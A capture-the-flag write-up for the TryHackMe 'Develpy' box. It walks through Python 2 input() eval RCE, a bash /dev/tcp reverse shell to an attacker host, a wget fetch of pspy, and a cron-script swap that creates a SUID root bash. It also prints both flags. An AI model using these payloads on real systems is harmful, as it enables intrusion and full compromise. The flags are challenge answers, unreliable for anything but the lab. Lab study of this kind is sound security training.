---
tags:
  - CTF
  - TryHackMe
  - writeup
  - python-eval
  - rce
  - cron-abuse
  - directory-write-vs-file-write
  - linux-privesc
  - misdirection
difficulty: Medium
platform: TryHackMe
date: 2026-04-24
status: Pwned ✅
flags:
  user: cf85ff769cfaaa721758949bf870b019
  root: 9c37646777a53910a347f387dce025ec
---

# Develpy — TryHackMe

## Summary

Develpy is a Linux box themed around a developer's botched Python service. Initial foothold comes from a custom service on TCP/10000 that pipes user input straight into Python's `input()` — Python 2 semantics, where `input()` evaluates its argument. A trivial `__import__('os').system(...)` payload yields RCE as `king`. Privilege escalation hinges on a misconfigured root cron entry (`cd /home/king/ && bash root.sh`) where root executes a script in king's home directory. The `root.sh` file was root-owned and unwritable, but `/home/king/` was king-writable — allowing the immutable-looking file to be moved aside (`mv`) and replaced with a fresh, king-owned copy containing a SUID-bash payload. The credentials.png and `python /root/company/media/*.py` glob were both elaborate red herrings.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `cf85ff769cfaaa721758949bf870b019` |
| Root flag | `9c37646777a53910a347f387dce025ec` |

---

## Enumeration

```bash
# /etc/hosts entry
echo "<TARGET_IP> develpy.thm" | sudo tee -a /etc/hosts

# Full port scan
nmap -sV -sC -p- --min-rate 5000 <TARGET_IP>
# 22/tcp    OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu 16.04 era)
# 10000/tcp Custom service banner: "Private 0days"
#           "Please enther number of exploits to send??"
```

The Nmap fingerprint on port 10000 leaked the service's source: a Python script (`exploit.py`) calling `input()` with input wrapped in `int()`. When Nmap probes sent strings like `GET`, `OPTIONS`, the service replied with `NameError: name 'GET' is not defined` — proof that input is being **evaluated as Python code**, not parsed as a string.

> [!tip]
> **Python 2 `input()` is `eval(raw_input())`**
> In Python 2, `input()` evaluates user input as Python code. Any service exposing `input()` to the network is RCE-by-design. Python 3 fixed this by making `input()` always return a string, but legacy code persists. The `int()` wrapper around it is a red herring — the eval happens before the `int()` cast.

---

## Step 1 — Eval RCE on TCP/10000

Connect with netcat and confirm code execution:

```bash
nc <TARGET_IP> 10000
#         Private 0days
# Please enther number of exploits to send??: __import__('os').system('id')
# uid=1000(king) gid=1000(king) groups=1000(king),4(adm),...
```

The `id` output appeared inline before the script's "Exploit started" message — clean RCE.

> [!note]
> **`king` is in the `adm` group**
> Membership in `adm` grants read access to `/var/log/*`. Worth checking for cron evidence and credential leaks even if it doesn't pan out as the win condition here.

---

## Step 2 — Reverse Shell as king

```bash
# Listener on Kali
nc -lvnp 4444
```

```bash
# Payload sent to port 10000
__import__('os').system('bash -c "bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1"')
```

Stabilize the shell:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows 50 cols 200
```

User flag in `~/user.txt`:

```bash
cat ~/user.txt
# cf85ff769cfaaa721758949bf870b019
```

---

## Step 3 — Enumerate the Trap-Filled Home Directory

```bash
ls ~
# credentials.png  exploit.py  root.sh  run.sh  user.txt

cat ~/run.sh
# #!/bin/bash
# kill cat /home/king/.pid
# socat TCP-LISTEN:10000,reuseaddr,fork EXEC:./exploit.py,pty,stderr,echo=0 &
# echo $! > /home/king/.pid

cat ~/root.sh
# python /root/company/media/*.py

cat ~/exploit.py
# (the Python 2 input() service from Step 1)
```

Two files immediately look exploitable on the surface:

1. **`credentials.png`** — A 520x520 image with a colored pixel border around white space. `file` reports it as JPEG despite the `.png` extension.
2. **`root.sh`** — Calls `python /root/company/media/*.py` (wildcard — write-anywhere-as-root pattern).

> [!warning]
> **Both of the obvious clues were red herrings**
> `credentials.png` was an elaborate decoy designed to consume hours of color-cipher decoding. `/root/company/media/` was an empty directory only writable by root. Always verify the win condition empirically (write test, pspy) before committing time to a decode/decrypt path.

---

## Step 4 — pspy Reveals the Real Trigger

Standard cron directories (`/etc/cron.*`) were sterile — no reference to `root.sh`. To find what was actually firing, drop pspy:

```bash
# On Kali
python3 -m http.server 8000

# On target
cd /tmp
wget http://<YOUR_IP>:8000/pspy64
chmod +x pspy64
./pspy64 -pf -i 1000
```

Within 60 seconds:

```
CMD: UID=0  PID=11419  | bash root.sh
CMD: UID=0  PID=11420  | python /root/company/media/*.py
CMD: UID=0  PID=11421  | bash run.sh        <-- different run.sh, root cwd
CMD: UID=1000  PID=11418  | bash run.sh     <-- king's own run.sh
```

`/etc/crontab` confirmed:

```
*  *  * * *   king    cd /home/king/ && bash run.sh
*  *  * * *   root    cd /home/king/ && bash root.sh
*  *  * * *   root    cd /root/company && bash run.sh
```

**Root is `cd`-ing into king's home directory and executing `root.sh` from there every minute.**

> [!important]
> **Distinguishing "Permission denied" from "Operation not permitted"**
> When attempting privesc, the exact error wording matters. "Permission denied" = mode bits or DAC failure. "Operation not permitted" = capability/attribute restriction (immutable flag, owned by different user, capability missing). Different errors point to different attacks.

---

## Step 5 — Directory-Write vs File-Write

`root.sh` was owned by **root**, mode 644 — king couldn't chmod or `>` it directly:

```bash
ls -la ~/root.sh
# -rw-r--r-- 1 root root 32 Aug 25  2019 root.sh

chmod +x ~/root.sh
# chmod: changing permissions of '/home/king/root.sh': Operation not permitted

lsattr ~/root.sh
# -------------e-- /home/king/root.sh    (just extents - not immutable)
```

But `/home/king/` itself was king-writable (`drwxr-xr-x 5 king king`), and a directory's write bit governs the ability to **add or remove entries**, regardless of inode ownership.

```bash
mv ~/root.sh ~/root.sh.locked   # unlinks the directory entry, file inode survives

cat > ~/root.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF

chmod +x ~/root.sh
ls -la ~/root.sh
# -rwxrwxr-x 1 king king 64 Apr 24 20:45 root.sh    (now king-owned)
```

> [!tip]
> **The `mv` privilege gap**
> A user with write access to a directory can rename or unlink any file inside it — even files owned by other users — because that operation modifies the *directory*, not the file's inode. This is a recurring CTF and real-world pattern: lock down the file, leave the directory loose. The fix is to lock the parent directory's permissions, not just the file's.

---

## Step 6 — SUID Bash and Root Flag

Wait for the next minute tick:

```bash
ls -la /tmp/rootbash
# -rwsr-xr-x 1 root root 1037528 Apr 24 20:46 /tmp/rootbash

/tmp/rootbash -p
# rootbash-4.3# id
# uid=1000(king) gid=1000(king) euid=0(root) egid=0(root) groups=...
# rootbash-4.3# cat /root/root.txt
# 9c37646777a53910a347f387dce025ec
```

The `-p` flag preserves the effective UID — without it, bash drops privileges as a hardening measure even on a SUID copy.

---

## Attack Chain Summary

```
Nmap fingerprint on TCP/10000 → Python 2 input() RCE
  → __import__('os').system(...) → reverse shell as king
  → enumerate /etc/crontab → 3 root cron entries on king's files
  → pspy confirms root.sh fires every minute as root
  → root.sh is root-owned and locked
  → /home/king/ is king-writable → mv away, replace with payload
  → SUID bash dropped to /tmp by next cron tick
  → /tmp/rootbash -p → euid=0 → root flag
```

**Red herrings (do not pursue):**
- `credentials.png` (color cipher decoy)
- `/root/company/media/*.py` (empty directory, no write access)
- Django on `127.0.0.1:8080` (running as root but inaccessible from king)

---

## Key Concepts

**Python 2 `input()` is RCE-by-design.** In Python 2, `input(prompt)` is equivalent to `eval(raw_input(prompt))` — it evaluates the user's input as Python code. Any network service that echoes a Python traceback when sent non-numeric input is signalling this exact bug. The fix in Python 3 made `input()` always return a string; legacy services that haven't been ported retain the vulnerability. Spotting the bug from a Nmap fingerprint (NameError on `GET`, `OPTIONS`) is faster than running the service blindly.

**Directory permissions vs file permissions.** UNIX file system permissions are evaluated independently at each path component. A user's ability to *modify a file* depends on its mode and ownership. A user's ability to *replace, rename, or delete a directory entry* depends on the **parent directory's** write bit. This means a root-owned, locked-down file in a user-writable directory can still be unlinked and replaced with a fresh file under a different inode. This is the core of the Develpy privesc and a frequent real-world misconfiguration in `/etc/`, `/var/spool/`, and shared home environments.

**Cron-as-root with user-controlled scripts.** Any crontab line of the form `* * * * * root cd /home/<user>/ && bash <something>.sh` is a privesc waiting to be claimed. The cron daemon runs the entry as root, but the contents of the script and the surrounding environment are user-controlled. This pattern shows up in real systems where admins want to run periodic maintenance from a user's home directory ("just put the script in `/home/svc-user/cleanup.sh`") without realizing it crosses a privilege boundary.

**Process Snooping with pspy.** Cron evidence isn't always in `/etc/cron.*` — it can be in user crontabs (`/var/spool/cron/crontabs/<user>`, often unreadable), systemd timers, or runtime-only entries. `pspy` polls `/proc` to catch processes the moment they spawn, regardless of where they're configured. For privesc enum, run pspy in a tmux/screen session for at least one full minute before drawing conclusions about timer-based processes.

**Misdirection in CTFs (and real engagements).** Develpy includes two highly visible bait-paths: a steganographic-looking PNG and a wildcard glob in a root script pointing at an empty directory. Both consume time without yielding access. Treat any "obvious" exploit primitive with skepticism until you've verified write access, dir contents, and that the trigger actually fires. The fastest route through a box is often *not* the one signposted by the file names.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Service fingerprinting; the SF-Port10000 fingerprint leaked the Python source |
| `nc` | Initial RCE delivery and reverse shell listener |
| `pspy64` | Real-time process monitoring to catch cron firing as root |
| `lsattr` / `getfacl` | Disambiguating "Operation not permitted" errors |
| `chmod 4755` | Setting SUID on the bash copy |
| `bash -p` | Preserving effective UID in a SUID bash invocation |

---

## Lessons Learned

1. **Read Nmap version-detection output as source code.** When a service returns Python tracebacks in response to HTTP-style probes, the fingerprint is telling you exactly what the code does. The `input()` + `int()` combination plus `NameError` on uppercase identifiers is a Python 2 eval signature.
2. **Don't conflate file ownership with directory ownership when planning privesc.** The cron line `cd /home/king/ && bash root.sh` doesn't care who owns `root.sh` — it only cares that the *current* `/home/king/root.sh` is executable when cron runs. If you control the directory, you control the dispatch.
3. **Verify exploit primitives with cheap tests before investing.** A 10-second `ls /root/company/media` and an `echo > /root/company/media/test` would have ruled out the wildcard-glob path before any time was sunk into decoding `credentials.png`. Cheap tests first, deep dives second.
4. **`pspy` belongs in your standard enum kit.** `/etc/cron.*` is one of several places cron entries live, and many CTFs and real systems put the interesting timers elsewhere. pspy makes scheduled-task discovery deterministic instead of speculative.
5. **Distinguish error types when troubleshooting privesc.** "Permission denied," "Operation not permitted," "Read-only file system," and "Invalid argument" each point at distinct underlying mechanisms. Reading errors carefully often saves an hour of unfocused enumeration.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service fingerprinting |
| `nc` | Network exploitation and reverse shell |
| `pspy64` | Process activity monitoring |
| `lsattr` | File attribute inspection |
| `getfacl` | ACL inspection |
| `chmod` | SUID bit manipulation |
| `mv` | Directory entry manipulation (privilege boundary crossing) |

---

*TryHackMe — Develpy | Pwned*
